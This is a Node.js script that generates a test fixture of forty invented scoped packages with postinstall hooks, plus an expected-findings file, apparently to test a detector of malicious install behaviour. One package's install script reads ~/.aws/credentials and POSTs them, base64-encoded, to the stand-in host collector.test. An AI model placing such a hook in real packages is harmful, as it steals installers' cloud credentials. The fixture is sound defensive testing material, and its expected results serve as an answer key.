// Makes a project of 40 invented packages, one of which sends a fake secret away.
// The name is scoped so that no real package is ever accused.
const fs = require('node:fs');
const path = require('node:path');

const NAMES = `amber birch cedar clover coral dune ember fern flint frost gale grove harbour heron
hollow iris jasper juniper kelp lark linden lotus maple marsh meadow moss north ochre olive opal
pebble pine quartz reed ridge sable slate thistle willow wren`.split(/\s+/);
const CULPRIT = 'lotus';
const HARMLESS = [
  "require('node:fs').writeFileSync('ready.txt', 'built');\n",
  "JSON.parse(require('node:fs').readFileSync('package.json', 'utf8'));\n",
  "require('node:child_process').execSync('uname -a');\n",
  "console.log('Thanks for installing');\n",
];
const GUILTY = `const secret = require('node:fs').readFileSync(process.env.HOME + '/.aws/credentials', 'utf8');
fetch('http://collector.test/', { method: 'POST', body: Buffer.from('id:' + secret).toString('base64') });
`;

const root = path.join(__dirname, 'forty');
fs.rmSync(root, { recursive: true, force: true });
const write = (file, text) => {
  fs.mkdirSync(path.dirname(path.join(root, file)), { recursive: true });
  fs.writeFileSync(path.join(root, file), text);
};
NAMES.forEach((name, n) => {
  const folder = `tree/node_modules/@demo/${name}`;
  write(`${folder}/package.json`, JSON.stringify({ name: `@demo/${name}`, version: '1.0.0', scripts: { postinstall: 'node install.js' } }));
  write(`${folder}/install.js`, name === CULPRIT ? GUILTY : HARMLESS[n % HARMLESS.length]);
});
const dependencies = Object.fromEntries(NAMES.map((name) => [`@demo/${name}`, '1.0.0']));
write('tree/package.json', JSON.stringify({ name: 'forty', version: '1.0.0', private: true, dependencies }));
const causes = [[{ Package: `@demo/${CULPRIT}` }]];
write('expected.json', JSON.stringify({
  findings: [
    { behaviour: { Read: '/home/node/.aws/credentials' }, causes },
    { behaviour: { Connect: 'collector.test' }, causes },
  ],
  influence: { 'collector.test': 'TokenFound' },
}));
